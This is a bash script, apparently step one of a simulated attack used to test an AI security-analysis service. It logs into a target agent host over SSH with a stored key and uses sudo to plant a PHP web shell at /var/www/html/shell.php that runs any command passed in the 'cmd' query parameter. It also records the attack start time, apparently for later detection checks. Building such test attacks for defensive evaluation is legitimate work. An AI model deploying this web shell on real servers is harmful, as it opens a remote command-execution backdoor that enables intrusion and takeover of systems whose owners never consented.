#!/usr/bin/env bash
set -euo pipefail

CONF_FILE="${CONF_FILE:-/etc/ai-runner.conf}"
SSH_KEY="${SSH_KEY:-/opt/ai-analysis-service/ssh/ai_runner_ed25519}"
TARGET_AGENT_ID="${TARGET_AGENT_ID:-002}"
TARGET_IP="${TARGET_IP:-}"
SSH_USER="${SSH_USER:-}"

read_conf_value() {
  local key="$1"
  [[ -f "$CONF_FILE" ]] || return 0
  awk -v k="$key" '
    $0 ~ ("^[[:space:]]*" k "=") {
      line=$0
      sub(/^[[:space:]]*[^=]+=/, "", line)
      gsub(/^[[:space:]]+|[[:space:]]+$/, "", line)
      print line
    }
  ' "$CONF_FILE" | tail -n 1
}

if [[ -z "$SSH_USER" ]]; then
  SSH_USER="$(read_conf_value SSH_USER)"
fi
if [[ -z "$SSH_USER" ]]; then
  SSH_USER="ms"
fi

if [[ -z "$TARGET_IP" ]]; then
  HOST_MAP="$(read_conf_value SSH_HOST_MAP)"
  HOST_MAP="${HOST_MAP%\"}"
  HOST_MAP="${HOST_MAP#\"}"
  if [[ -n "$HOST_MAP" ]]; then
    if [[ "$HOST_MAP" == \{* && "$HOST_MAP" == *\} ]]; then
      TARGET_IP="$(printf '%s' "$HOST_MAP" | sed -E 's/^\{//; s/\}$//' | tr ',' '\n' | sed -E 's/"//g; s/[[:space:]]//g' | awk -F: -v aid="$TARGET_AGENT_ID" '$1==aid {print $2}' | tail -n 1)"
    else
      TARGET_IP="$(tr ',' '\n' <<<"$HOST_MAP" | sed -E 's/[[:space:]]//g' | awk -F= -v aid="$TARGET_AGENT_ID" '$1==aid {print $2}' | tail -n 1)"
    fi
  fi
fi

if [[ -z "$TARGET_IP" ]]; then
  echo "ERROR: 未解析到 TARGET_IP。请设置 TARGET_IP 或检查 ${CONF_FILE} 里的 SSH_HOST_MAP。"
  exit 1
fi

if [[ ! -f "$SSH_KEY" ]]; then
  echo "ERROR: SSH key 不存在: $SSH_KEY"
  exit 1
fi

START_TS="$(date -u +"%Y-%m-%dT%H:%M:%SZ")"
echo "[1/2] 攻击开始时间(UTC): $START_TS"
echo "$START_TS" >/tmp/webshell_step1_start_ts.txt

echo "[2/2] 在 agent ${TARGET_AGENT_ID}(${TARGET_IP}) 落地 WebShell 文件..."
SSH_BASE_OPTS=(
  -i "$SSH_KEY"
  -o IdentitiesOnly=yes
  -o BatchMode=yes
  -o PreferredAuthentications=publickey
  -o PubkeyAuthentication=yes
  -o StrictHostKeyChecking=accept-new
  -o ConnectTimeout=10
)

if ! ssh "${SSH_BASE_OPTS[@]}" "${SSH_USER}@${TARGET_IP}" 'echo SSH_KEY_OK >/dev/null'; then
  echo "ERROR: 公钥认证失败（未回退密码）。请检查远端 ${SSH_USER}@${TARGET_IP} 的 ~/.ssh/authorized_keys 与目录权限。"
  exit 1
fi

ssh "${SSH_BASE_OPTS[@]}" "${SSH_USER}@${TARGET_IP}" 'sh -s' <<'EOF'
set -e
sudo mkdir -p /var/www/html
echo '<?php if(isset($_GET["cmd"])) { system($_GET["cmd"]); } ?>' | sudo tee /var/www/html/shell.php >/dev/null
sudo chown www-data:www-data /var/www/html/shell.php 2>/dev/null || true
sudo chmod 0644 /var/www/html/shell.php
ls -l /var/www/html/shell.php
EOF

END_TS="$(date -u +"%Y-%m-%dT%H:%M:%SZ")"
echo "完成。结束时间(UTC): $END_TS"
echo "起始时间已写入: /tmp/webshell_step1_start_ts.txt"
